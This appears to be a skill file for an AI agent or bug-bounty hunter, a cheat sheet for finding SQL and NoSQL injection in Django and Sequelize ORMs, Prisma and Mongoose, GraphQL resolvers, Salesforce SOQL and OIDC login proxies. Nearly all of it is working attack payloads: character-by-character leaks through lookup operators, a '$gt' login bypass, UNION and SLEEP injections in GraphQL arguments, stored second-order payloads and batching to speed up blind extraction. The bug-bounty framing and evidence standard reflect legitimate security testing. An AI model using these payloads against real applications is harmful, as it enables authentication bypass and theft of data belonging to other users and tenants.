---
name: hunt-orm-graphql-sqli
description: Modern-surface SQLi — Django ORM lookup abuse (__startswith/__icontains blind leak, CVE-2024-42005 raw-fragment), Sequelize raw-fragment (GHSA-wrh9-cjv3-2hpw), Prisma/Mongoose {"$gt":""} auth bypass, GraphQL variable/argument injection + time-blind in resolvers, second-order SOQL (Salesforce), OIDC-proxy backend injection. Use on Django/Sequelize/Prisma stacks, /graphql endpoints, Salesforce-connected apps.
sources: github_security_advisories, hackerone_public, django_sequelize_changelogs, snyk_research
report_count: 12
---

## ORM Lookup Leak (Django-style)

```
GET /users?password__startswith=a   → 200 (prefix true) vs 404 (false)
GET /users?email__icontains=@gmail  → row count differential
```
- `__startswith`/`__istartswith`/`__regex` on secret fields = char oracle.
- CVE-2024-42005: raw fragment in `order_by`/`annotate` — probe
  `?order=(CASE WHEN 1=1 THEN name ELSE note END)` row-order flip.
- Sequelize GHSA-wrh9-cjv3-2hpw: JSON `order`/`where` with `sequelize.literal`
  passthrough — send `{"order":[[{"raw":"(SELECT SLEEP(3))"}]]}` timing test.

## Prisma / Mongoose Auth Bypass

```
{"email":"admin","password":{"$gt":""}}        → Prisma loose filter
{"email":{"$regex":"^adm"}}                    → prefix enum
```
Same engine as nosqli skill for exfil; here the win is reaching the
SQL-backed API behind the ORM with bypassed auth first.

## GraphQL Variable Injection

```graphql
query($id:String!){ user(id:$id){ email passwordHash } }
{"id":"1 UNION SELECT 1,2,version()-- -"}
{"id":"1' AND SLEEP(3)-- -"}                    → time-blind in resolver
```
- Introspection first: `{"query":"{__schema{types{name}}}"}` → field map →
  inject into `id`/`search`/`filter` args only (typed args reflect to SQL).
- Batching: alias-stacked blind (`a:user(id:"1 AND ..."),b:user(id:"...")`)
  multiplies oracle throughput per request.

## Second-Order SOQL (Salesforce-pattern)

1. Store payload in profile/feedback field: `test' OR '1'='1`.
2. Trigger: admin export/report/search renders stored value into SOQL →
   differential in export row count. Two-request chain; evidence both.

## OIDC-Proxy Backend

- Login goes through OIDC proxy to SQL user store; inject in
  `username` pre-auth field: `admin' AND SLEEP(3)-- -` delays token issuance.
  Time the token endpoint, not the page.

## Evidence Standard

SOLID = data from another row/tenant via ORM/GraphQL arg + replayable
request pair. Blind = prefix log + differential table. Report: schema source
(introspection/type), injected arg, TRUE/FALSE pair, extracted sample.
